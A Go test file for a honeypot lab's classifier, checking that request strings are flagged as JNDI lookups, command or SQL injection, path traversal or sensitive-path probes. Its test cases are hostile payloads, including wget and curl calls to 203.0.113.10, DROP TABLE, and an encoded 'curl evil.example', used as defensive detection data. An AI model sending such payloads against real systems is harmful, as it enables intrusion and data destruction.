package honeypot

import (
	"net/http"
	"testing"

	"github.com/f-bahesna/ai-honeypot-lab/internal/events"
)

func TestClassify(t *testing.T) {
	cases := []struct {
		in, name string
		sev      events.Severity
		typ      events.Type
	}{
		{"/index.html? ", "", events.SeverityLow, events.TypeHoneypotConnection},
		{"/? Mozilla ${JNDI:ldap://203.0.113.10/a}", "jndi_lookup", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/cgi-bin/ping?ip=1.1.1.1;wget http://203.0.113.10/x.sh", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/api?q=$(curl 203.0.113.10)", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/x?cmd=/bin/sh -c id", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1' OR '1'='1", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1 or 1=1", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1 UNION/**/ALL SELECT null", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1; DROP TABLE users", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/item?id=1 AND SLEEP(5)", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"username=admin'--&password=x", "sql_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		// Ordinary text that must stay quiet.
		{"/search?q=O'Reilly or Orwell", "", events.SeverityLow, events.TypeHoneypotConnection},
		{"/search?q=student union selection 2026", "", events.SeverityLow, events.TypeHoneypotConnection},
		{"/static/../../etc/passwd?", "path_traversal", events.SeverityHigh, events.TypeHoneypotConnection},
		{"/.env?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		{"/.git/config?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		{"/WP-LOGIN.PHP?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		// Known false negative, kept as documentation: an encoded payload
		// the rules do not decode slips through as "low".
		{"/x?c=Y3VybCBldmlsLmV4YW1wbGU=", "", events.SeverityLow, events.TypeHoneypotConnection},
		// Known false positive: a harmless search for the word "cat".
		{"/search?q=dog | cat", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
	}
	for _, tc := range cases {
		got := Classify(tc.in)
		if got.Name != tc.name || got.Severity != tc.sev || got.Type != tc.typ {
			t.Errorf("Classify(%q) = %+v, want %s/%s/%s", tc.in, got, tc.name, tc.typ, tc.sev)
		}
	}
}

func TestClassifyHeaders(t *testing.T) {
	const jndi = "${jndi:ldap://203.0.113.10/a}"
	ind, name := ClassifyHeaders(http.Header{"X-Forwarded-For": {"10.0.0.1", jndi}, "X-Api-Version": {jndi}, "Accept": {"*/*"}})
	if ind.Name != "jndi_lookup" || name != "X-Api-Version" {
		t.Errorf("got %+v in %q", ind, name)
	}
	// Normal headers contain ";" followed by words that are also commands.
	ind, name = ClassifyHeaders(http.Header{"Cookie": {"session=1; id=5; sh=2"}, "Accept": {"text/html;q=0.9"}})
	if ind.Name != "" || name != "" {
		t.Errorf("false alarm: %+v in %q", ind, name)
	}
}
